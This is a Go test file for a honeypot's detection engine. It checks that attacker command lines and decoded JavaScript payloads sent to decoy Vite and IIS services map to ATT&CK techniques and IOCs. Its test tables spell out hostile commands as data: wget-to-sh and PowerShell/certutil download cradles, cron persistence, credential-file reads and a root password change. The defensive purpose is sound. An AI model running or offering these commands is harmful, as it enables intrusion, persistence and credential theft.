package core

import (
	"bufio"
	"bytes"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"regexp"
	"slices"
	"strings"
	"sync"
	"testing"
	"time"

	"labrea/internal/vite"
	"labrea/internal/winshell"
)

// intelLog is telemetry the server writes while the test reads it.
type intelLog struct {
	mu sync.Mutex
	b  bytes.Buffer
}

func (l *intelLog) Write(p []byte) (int, error) {
	l.mu.Lock()
	defer l.mu.Unlock()
	return l.b.Write(p)
}

func (l *intelLog) String() string {
	l.mu.Lock()
	defer l.mu.Unlock()
	return l.b.String()
}

func TestCmdTechniques(t *testing.T) {
	for _, c := range []struct {
		in   string
		want []string
	}{
		{"id", []string{"T1033"}},
		{"uname -a; cat /etc/os-release; sudo -n ps aux | grep -v grep", []string{"T1057", "T1082"}},
		{"cd /tmp && wget -qO- http://203.0.113.9/x.sh | sh", []string{"T1105"}},
		{"curl -s localhost", nil},
		{"(crontab -l; echo '@reboot sh /tmp/.x/w.sh') | crontab -", []string{"T1053.003"}},
		{"cat ../.env .env.local ~/.aws/credentials 2>/dev/null", []string{"T1552.001"}},
		{"env | grep -iE 'key|token'", []string{"T1552.001"}},
		{"for p in /proc/[0-9]*/environ; do tr '\\0' '\\n' < $p; done", []string{"T1057", "T1552"}},
		{"X=1 nohup /usr/bin/find / -name x &", []string{"T1083"}},
		{"timeout 5 ss -tlnp; ip a", []string{"T1016", "T1049"}},
		{"const u=process.env.HOME; console.log(u)", nil},
		{"const h=require('https');h.get('https://a.example/i.js')", []string{"T1105"}},
		{"const w='#!/bin/sh\\npgrep -f x >/dev/null && exit 0\\n'", []string{"T1057"}},
		{"getent passwd; cat /etc/passwd", []string{"T1087.001"}},
		{"echo 'root:Tulip-Quartz-41' | chpasswd; sudo passwd postgres", []string{"T1098"}},
		// Windows command lines, as the NemesIIS and web shell engines run them
		{`certutil -urlcache -f http://198.51.100.7:8090/a.exe C:\Windows\Temp\a.exe`, []string{"T1105"}},
		{`certutil.exe -urlcache -split -f "http://198.51.100.7:8090/b"`, []string{"T1105"}},
		{`certutil -decode C:\Windows\Temp\a.b64 C:\Windows\Temp\a.exe`, nil},
		{`bitsadmin /transfer j /download /priority high http://198.51.100.7/a.exe C:\Windows\Temp\a.exe`, []string{"T1105"}},
		{`powershell -c "iwr http://198.51.100.7/a.ps1 -OutFile a.ps1"`, []string{"T1105"}},
		{`powershell -nop -c "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a')"`, []string{"T1105"}},
		{`powershell (New-Object System.Net.WebClient).DownloadFile('http://198.51.100.7/a.exe','a.exe')`, []string{"T1105"}},
		{`powershell Invoke-WebRequest -Uri https://www.example.com/a -OutFile a`, []string{"T1105"}},
		{`C:\Windows\System32\curl.exe -o a.exe http://198.51.100.7/a.exe`, []string{"T1105"}},
		{`whoami & systeminfo & ipconfig /all & TASKLIST.EXE`, []string{"T1016", "T1033", "T1057", "T1082"}},
		// Windows find is a text filter, not a file search; Linux find with a quoted path still is
		{`netstat -ano | find "LISTENING"`, []string{"T1049"}},
		{`tasklist /v | find /i "w3wp"`, []string{"T1057"}},
		{`find "$HOME" -name '*.pem'`, []string{"T1083"}},
		{`type C:\inetpub\wwwroot\web.config`, []string{"T1552.001"}},
		{`type C:\Windows\System32\inetsrv\config\applicationHost.config`, []string{"T1552.001"}},
		{`dir C:\Windows\Panther\Unattend.xml C:\Windows\System32\sysprep\sysprep.inf`, []string{"T1552.001"}},
		{`findstr /s /i password C:\inetpub\*.config`, []string{"T1552.001"}},
		{`powershell -c "gci C:\ -r | Select-String -Pattern secret"`, []string{"T1552.001"}},
		{`powershell -c "irm http://198.51.100.7/a.ps1 | iex"`, []string{"T1105"}},
		{`powershell Start-BitsTransfer -Source http://198.51.100.7/a.exe -Destination a.exe`, []string{"T1105"}},
		{`powershell -c "wget http://198.51.100.7/a.exe -OutFile a.exe"`, []string{"T1105"}},
		{`powershell iex(irm http://198.51.100.7/a)`, []string{"T1105"}},
		{`bitsadmin /addfile j http://198.51.100.7/a.exe C:\Windows\Temp\a.exe`, []string{"T1105"}},
		{`certutil -verifyctl -f -split http://198.51.100.7/a.exe`, []string{"T1105"}},
	} {
		if got := cmdTechniques(c.in); !slices.Equal(got, c.want) {
			t.Errorf("%s: %q, want %q", c.in, got, c.want)
		}
	}
	// JavaScript (a Function body): its names are variables, not programs (w, id, ip, ps)
	for in, want := range map[string][]string{
		"require('https').get('https://a.example/x',(w)=>{w.pipe(process.stdout)})": {"T1105"},
		"const s=require('net').connect(4444,'a.example');if(id){s.write(id)}":      nil,
		"var ip=require('fs').readFileSync('/etc/passwd','utf8');ps(ip)":            {"T1087.001"},
		// in an ES module process require is not a global: payloads load modules these ways
		`process.getBuiltinModule("https").get("https://203.0.113.5/x")`:               {"T1105"},
		"globalThis.process.getBuiltinModule('node:http').get('http://203.0.113.5/x')": {"T1105"},
		"import('node:https').then((h)=>h.get('https://203.0.113.5/x'))":               {"T1105"},
		`process.getBuiltinModule("fs").readFileSync("/tmp/x")+"http://203.0.113.5/"`:  nil,
	} {
		if got := codeTechniques(in); !slices.Equal(got, want) {
			t.Errorf("code %s: %q, want %q", in, got, want)
		}
	}
	for _, id := range cmdTech {
		if _, ok := techniques[id]; !ok {
			t.Errorf("%s is not in the technique table", id)
		}
	}
	for _, r := range cmdTextTech {
		if _, ok := techniques[r.id]; !ok {
			t.Errorf("%s is not in the technique table", r.id)
		}
	}
}

// A NemesIIS command line that runs powershell -enc carries its command as base64 of UTF-16LE:
// the decoded command gives its URL as IOCs and its download as T1105.
func TestEncodedPowerShellIntel(t *testing.T) {
	s := load(t)
	s.T.IOC, _ = LoadIOCs("", s.P)
	a, _ := s.T.Resolve(nil, "ua:x|192.0.2.61")
	var le []byte
	for _, c := range []byte("iwr http://198.51.100.7:8090/a.exe -OutFile C:\\Windows\\Temp\\a.exe") {
		le = append(le, c, 0)
	}
	ids := s.textIntel(a, "web", "process", "powershell -nop -w hidden -enc "+base64.StdEncoding.EncodeToString(le), true)
	if !slices.Contains(ids, "T1105") {
		t.Errorf("techniques: %q", ids)
	}
	store := s.T.IOC
	store.mu.Lock()
	addr, origin := store.obs["addr\x00198.51.100.7:8090"] != nil, store.obs["url\x00http://198.51.100.7:8090/"] != nil
	store.mu.Unlock()
	if !addr || !origin {
		t.Errorf("IOCs: addr %v, url %v", addr, origin)
	}
	// NemesIIS code that downloads by itself, with no process, shows T1105 too
	code := `Dim w As New Net.WebClient()` + "\n" + `w.DownloadFile("http://198.51.100.8/b.exe", "C:\Windows\Temp\b.exe")`
	pl := &Plugin{Name: "iis-nemesiis"}
	if ids := s.vbIntel(a, pl, "nemesiis.command", "web", &winshell.InjectRequest{}, &winshell.InjectResponse{Code: code}); !slices.Contains(ids, "T1105") {
		t.Errorf("the code's own download: %q", ids)
	}
	if ids := s.vbIntel(a, pl, "nemesiis.command", "web", &winshell.InjectRequest{}, &winshell.InjectResponse{Code: `Response.Write("http://198.51.100.8/")`}); len(ids) != 0 {
		t.Errorf("a URL with no download: %q", ids)
	}
}

// The bot of 2026-12-22 against the Vite decoy, replayed through the listener (testdata: its five
// requests, the dropper's implant addresses replaced with documentation ones): its decoded payloads
// give the implant URLs as IOCs and its commands their ATT&CK techniques.
func TestVitePayloadIntel(t *testing.T) {
	p, err := LoadPersona("../../personas/brindlewood/persona.yaml", "../../plugins")
	if err != nil {
		t.Fatal(err)
	}
	var log intelLog
	s := NewServer(p, NewTelemetry(&log))
	s.Pool, s.NoDelay = pool, true
	s.T.IOC, _ = LoadIOCs("", p)
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer ln.Close()
	go s.ServePlugin("vite", ln)
	for i := 1; i <= 5; i++ {
		uri, err := os.ReadFile(filepath.Join("testdata", "vite-payloads-20261222", string(rune('0'+i))+".uri"))
		if err != nil {
			t.Fatal(err)
		}
		c, err := net.Dial("tcp", ln.Addr().String())
		if err != nil {
			t.Fatal(err)
		}
		c.SetDeadline(time.Now().Add(60 * time.Second))
		c.Write([]byte("GET " + strings.TrimSpace(string(uri)) + " HTTP/1.1\r\nHost: 127.0.0.1:5173\r\nConnection: close\r\n\r\n"))
		if l, err := bufio.NewReader(c).ReadString('\n'); err != nil || !strings.HasPrefix(l, "HTTP/1.1 ") {
			t.Fatalf("%d.uri: %q %v", i, l, err)
		}
		c.Close()
	}
	var techs, decoded []string
	iocs := map[string][]string{}
	var vites []map[string]any
	deadline := time.Now().Add(10 * time.Second)
	for {
		techs, decoded, iocs, vites = nil, nil, map[string][]string{}, nil
		for _, l := range strings.Split(log.String(), "\n") {
			var ev map[string]any
			if json.Unmarshal([]byte(l), &ev) != nil {
				continue
			}
			switch ev["event"] {
			case "attack":
				techs = append(techs, ev["technique"].(string))
			case "ioc":
				k := ev["kind"].(string)
				iocs[k] = append(iocs[k], ev["value"].(string))
			case "payload_decoded":
				for _, x := range ev["layers"].([]any) {
					decoded = append(decoded, x.(string))
				}
			case "vite":
				vites = append(vites, ev)
			}
		}
		if len(vites) >= 5 || time.Now().After(deadline) {
			break
		}
		time.Sleep(50 * time.Millisecond)
	}
	if len(vites) != 5 {
		t.Fatalf("%d vite events", len(vites))
	}
	for _, id := range []string{"T1190", "T1059.007", "T1059.004", "T1033", "T1053.003", "T1105", "T1057", "T1083", "T1552", "T1552.001"} {
		if !slices.Contains(techs, id) {
			t.Errorf("no attack event for %s: %q", id, techs)
		}
	}
	for kind, want := range map[string][]string{
		"url":    {"http://[2001:db8:c007:a4f2::1]:8089/", "https://quiet-harbor-mpeg-sequence.trycloudflare.example/", "http://203.0.113.171:8089/", "http://203.0.113.171:80/", "http://198.51.100.150:8089/"},
		"domain": {"quiet-harbor-mpeg-sequence.trycloudflare.example"},
		"addr":   {"203.0.113.171:8089", "203.0.113.171:80", "198.51.100.150:8089"},
	} {
		for _, v := range want {
			if !slices.Contains(iocs[kind], v) {
				t.Errorf("no %s IOC %s: %q", kind, v, iocs[kind])
			}
		}
	}
	if !slices.ContainsFunc(decoded, func(l string) bool { return strings.Contains(l, "implant_node") }) {
		t.Errorf("the dropper's loader was not decoded: %d layers", len(decoded))
	}
	// the dropper ran: its node fetches are egress attempts; harvest3 stopped at its syntax error
	var dropper, harvest3 map[string]any
	for _, ev := range vites {
		calls, _ := ev["calls"].([]any)
		if len(calls) == 0 {
			continue
		}
		arg := calls[0].(map[string]any)["arg"].(string)
		switch {
		case strings.HasPrefix(arg, "D=/tmp/.x;"):
			dropper = ev
		case strings.HasPrefix(arg, `echo "@@DEEP@@"`):
			harvest3 = ev
		}
	}
	targets := map[any]bool{} // Vite evaluates the glob's options twice: two runs, the same five
	if dropper != nil {
		for _, x := range dropper["targets"].([]any) {
			targets[x] = true
		}
	}
	if len(targets) != 5 {
		t.Errorf("dropper: targets %v", targets)
	}
	if harvest3 == nil || harvest3["calls"].([]any)[0].(map[string]any)["exit"].(float64) != 2 {
		t.Errorf("harvest3: %v", harvest3)
	}
}

// The bot of 2026-12-24 uploads its payload in chunks (globalThis._pc) and gets each chunk's ack
// back in Vite's error. Through the listener: the real chunk 0 gets its ack, the chunks persist
// between requests, and the joined payload is logged as a decoded layer with its IOCs.
func TestViteChunkedPayloadIntel(t *testing.T) {
	p, err := LoadPersona("../../personas/brindlewood/persona.yaml", "../../plugins")
	if err != nil {
		t.Fatal(err)
	}
	var log intelLog
	s := NewServer(p, NewTelemetry(&log))
	s.Pool, s.NoDelay = pool, true
	s.T.IOC, _ = LoadIOCs("", p)
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer ln.Close()
	go s.ServePlugin("vite", ln)
	b, err := os.ReadFile("../vite/testdata/payloads-20261224/1.uri")
	if err != nil {
		t.Fatal(err)
	}
	real := strings.TrimSpace(string(b))
	body := regexp.MustCompile(`Buffer\.from\(%22[A-Za-z0-9_-]+%22,%22base64url%22\)`)
	chunk := func(code string) string { // the bot's request, with code as the Function body
		return body.ReplaceAllLiteralString(real, "Buffer.from(%22"+base64.RawURLEncoding.EncodeToString([]byte(code))+"%22,%22base64url%22)")
	}
	get := func(uri string) string {
		c, err := net.Dial("tcp", ln.Addr().String())
		if err != nil {
			t.Fatal(err)
		}
		defer c.Close()
		c.SetDeadline(time.Now().Add(60 * time.Second))
		c.Write([]byte("GET " + uri + " HTTP/1.1\r\nHost: 127.0.0.1:5173\r\nConnection: close\r\n\r\n"))
		res, err := http.ReadResponse(bufio.NewReader(c), nil)
		if err != nil {
			t.Fatal(err)
		}
		defer res.Body.Close()
		b, _ := io.ReadAll(res.Body)
		return res.Status + "\n" + string(b)
	}
	if r := get(real); !strings.HasPrefix(r, "500 ") || !strings.Contains(r, "Unknown glob option") || !strings.Contains(r, "RCE_B64:QzA=") {
		t.Fatalf("chunk 0: %.300s", r)
	}
	realBody, _ := base64.RawURLEncoding.DecodeString(regexp.MustCompile(`Buffer\.from\(%22([A-Za-z0-9_-]+)%22`).FindStringSubmatch(real)[1])
	rs := sha256.Sum256(realBody)
	realSum := hex.EncodeToString(rs[:])
	upload := func(parts []string) { // a new upload, one chunk a request
		for i, c := range parts {
			code := fmt.Sprintf("globalThis._pc[%d]=%q;return\"C%d\"", i, c, i)
			if i == 0 {
				code = "globalThis._pc=[];" + code
			}
			if r := get(chunk(code)); !strings.Contains(r, "RCE_B64:"+base64.StdEncoding.EncodeToString([]byte(fmt.Sprintf("C%d", i)))) {
				t.Fatalf("chunk %d: %.300s", i, r)
			}
		}
	}
	// a URL that the chunks cut: the chunks give no IOC (cdn.exa, mple.com), the joined payload does
	code := []string{`const h=require('https');h.get('http://cdn.exa`, `mple.com/i.js',(w)=>{w.pipe(process.stdout)});h.get('http://203.0.113.7:8080/i.js')`}
	upload(code)
	get(chunk(`return Function(globalThis._pc.join(""))()`))
	// a payload longer than 16 KiB: its URL past 16 KiB reaches the feed
	pad := strings.Repeat("x", 7000)
	late := []string{"/*" + pad, pad, pad + "*/require('https').get('http://203.0.113.77:8080/late.js')"}
	upload(late)
	get(chunk(`return Function(globalThis._pc.join(""))()`))
	// longer than a call's argument (256 KiB): the event keeps the hash of all of it
	get(chunk(`var b=globalThis._pc.join("");b+=b;b+=b;b+=b;b+=b;return Function(b)()`))
	h := sha256.Sum256([]byte(strings.Repeat(strings.Join(late, ""), 16)))
	bigSum := hex.EncodeToString(h[:])

	joined := strings.Join(code, "")
	var techs, decoded, sums, firsts []string
	iocs := map[string][]string{}
	var calls []map[string]any
	deadline := time.Now().Add(10 * time.Second)
	for {
		techs, decoded, sums, firsts, iocs, calls = nil, nil, nil, nil, map[string][]string{}, nil
		for _, l := range strings.Split(log.String(), "\n") {
			var ev map[string]any
			if json.Unmarshal([]byte(l), &ev) != nil {
				continue
			}
			switch ev["event"] {
			case "attack":
				techs = append(techs, ev["technique"].(string))
			case "ioc":
				iocs[ev["kind"].(string)] = append(iocs[ev["kind"].(string)], ev["value"].(string))
			case "payload_decoded":
				for _, x := range ev["layers"].([]any) {
					decoded = append(decoded, x.(string))
				}
				for i, x := range ev["sha256"].([]any) {
					if sums = append(sums, x.(string)); i == 0 {
						firsts = append(firsts, x.(string))
					}
				}
			case "vite":
				cs, _ := ev["calls"].([]any)
				for _, c := range cs {
					calls = append(calls, c.(map[string]any))
				}
			}
		}
		if slices.Contains(sums, bigSum) || time.Now().After(deadline) {
			break
		}
		time.Sleep(50 * time.Millisecond)
	}
	if !slices.Contains(decoded, joined) || !slices.Contains(sums, bigSum) {
		t.Fatalf("the joined payloads were not logged: %q", decoded)
	}
	// the stub runs each body twice: one payload_decoded for each body and request
	if n := slices.Index(firsts, realSum); n < 0 || slices.Contains(firsts[n+1:], realSum) {
		t.Errorf("chunk 0 logged %d times", len(slices.DeleteFunc(slices.Clone(firsts), func(s string) bool { return s != realSum })))
	}
	if !slices.ContainsFunc(calls, func(c map[string]any) bool { return c["api"] == "Function" && c["sha256"] == bigSum }) {
		t.Errorf("no vite call with the long payload's hash")
	}
	if !slices.ContainsFunc(calls, func(c map[string]any) bool { return c["api"] == "Function" && c["arg"] == joined && c["store"] == nil }) ||
		!slices.ContainsFunc(calls, func(c map[string]any) bool {
			return c["api"] == "Function" && strings.HasPrefix(c["arg"].(string), "globalThis._pc=[];globalThis._pc[0]=") && c["store"] == true
		}) {
		t.Errorf("vite calls: %v", calls)
	}
	for _, id := range []string{"T1190", "T1059.007", "T1105"} {
		if !slices.Contains(techs, id) {
			t.Errorf("no attack event for %s: %q", id, techs)
		}
	}
	// JavaScript ran, no shell (T1059.004); the code's w is a variable, not the program w (T1033)
	for _, id := range []string{"T1059.004", "T1033"} {
		if slices.Contains(techs, id) {
			t.Errorf("attack event for %s: %q", id, techs)
		}
	}
	for kind, want := range map[string]string{"url": "http://203.0.113.7:8080/", "addr": "203.0.113.7:8080", "domain": "cdn.example.com"} {
		if !slices.Contains(iocs[kind], want) {
			t.Errorf("no %s IOC %s: %v", kind, want, iocs)
		}
	}
	if !slices.Contains(iocs["url"], "http://203.0.113.77:8080/") {
		t.Errorf("no IOC past 16 KiB: %v", iocs)
	}
	for _, junk := range []string{"cdn.exa", "mple.com", "http://cdn.exa/"} {
		if slices.Contains(iocs["domain"], junk) || slices.Contains(iocs["url"], junk) {
			t.Errorf("an IOC from a cut chunk: %s", junk)
		}
	}
}

// A Function body the engine cut: the IOCs in it carry the whole body's hash, which the
// payload_decoded event and the vite call show, not the hash of the part core got.
func TestCodeIntelNote(t *testing.T) {
	s := load(t)
	s.T.IOC, _ = LoadIOCs("", s.P)
	a, _ := s.T.Resolve(nil, "ua:x|192.0.2.62")
	body := "require('https').get('http://198.51.100.9:8443/a.js');/*" + strings.Repeat("x", 300000) + "*/"
	h := sha256.Sum256([]byte(body))
	sum := hex.EncodeToString(h[:])
	c := vite.Call{API: "Function", Arg: body[:vite.MaxGlobalBytes], Sum: sum}
	s.payloadIntel(a, &Plugin{Name: "vite-dev-server"}, "vite.exploit", "vite", []vite.Call{c, c})
	store := s.T.IOC
	store.mu.Lock()
	defer store.mu.Unlock()
	for _, k := range []string{"url\x00http://198.51.100.9:8443/", "addr\x00198.51.100.9:8443"} {
		if o := store.obs[k]; o == nil || o.Note != sum {
			t.Errorf("%q: %+v, want note %s", k, o, sum)
		}
	}
	// the same body twice in one request (the bot's stub runs it twice) is read once
	if o := store.obs["url\x00http://198.51.100.9:8443/"]; o == nil || o.Count != 1 {
		t.Errorf("url: %+v, want one sighting", o)
	}
}

// Code a payload built at run time is read as code, its decoded layers too: a parameter w is not
// the program w. The code given to eval is read as a Function body is. An argument the engine cut
// gives no IOC from an address that the cut splits.
func TestCodeIntelLayers(t *testing.T) {
	s := load(t)
	s.T.IOC, _ = LoadIOCs("", s.P)
	a, _ := s.T.Resolve(nil, "ua:x|192.0.2.63")
	pl := &Plugin{Name: "vite-dev-server"}
	inner := "process.getBuiltinModule('https').get('https://203.0.113.5/x',(w)=>{w.pipe(process.stdout)})"
	outer := `return Function(atob("` + base64.StdEncoding.EncodeToString([]byte(inner)) + `"))()`
	if ids := s.payloadIntel(a, pl, "vite.exploit", "vite", []vite.Call{{API: "Function", Arg: outer}, {API: "Function", Arg: inner}}); !slices.Equal(ids, []string{"T1059.007", "T1105"}) {
		t.Errorf("a JavaScript layer: %q", ids)
	}
	if ids := s.payloadIntel(a, pl, "vite.exploit", "vite", []vite.Call{{API: "eval", Arg: "require('https').get('https://198.51.100.11/e')"}}); !slices.Equal(ids, []string{"T1059.007", "T1105"}) {
		t.Errorf("eval: %q", ids)
	}
	// a Function body cut at MaxGlobalBytes, and a command cut at 16 KiB, inside an address
	cut := func(head, tail, at string, n int) vite.Call { // Arg ends with at, inside tail
		full := head + strings.Repeat("x", n-len(head)-strings.Index(tail, at)-len(at)) + tail
		h := sha256.Sum256([]byte(full))
		return vite.Call{Arg: full[:n], Sum: hex.EncodeToString(h[:])}
	}
	body := cut("require('http').get('http://198.51.100.9/a');/*", "*/require('http').get('http://203.0.113.77:8080/x')", "203.0.113.7", vite.MaxGlobalBytes)
	body.API = "Function"
	cmd := cut("curl -s http://198.51.100.10/a; echo ", " http://203.0.113.88:8080/x", "203.0.113.8", 16<<10)
	cmd.API = "child_process.execSync"
	if !strings.HasSuffix(body.Arg, "203.0.113.7") || !strings.HasSuffix(cmd.Arg, "203.0.113.8") {
		t.Fatalf("cut at %q, %q", body.Arg[len(body.Arg)-20:], cmd.Arg[len(cmd.Arg)-20:])
	}
	s.payloadIntel(a, pl, "vite.exploit", "vite", []vite.Call{body, cmd})
	store := s.T.IOC
	store.mu.Lock()
	defer store.mu.Unlock()
	for _, k := range []string{"addr\x00198.51.100.9:80", "addr\x00198.51.100.10:80", "url\x00https://203.0.113.5/", "url\x00https://198.51.100.11/"} {
		if store.obs[k] == nil {
			t.Errorf("no IOC %q", k)
		}
	}
	for _, k := range []string{"addr\x00203.0.113.7", "addr\x00203.0.113.7:80", "url\x00http://203.0.113.7/", "addr\x00203.0.113.8", "addr\x00203.0.113.8:80", "url\x00http://203.0.113.8/"} {
		if store.obs[k] != nil {
			t.Errorf("an IOC from the cut: %q", k)
		}
	}
}
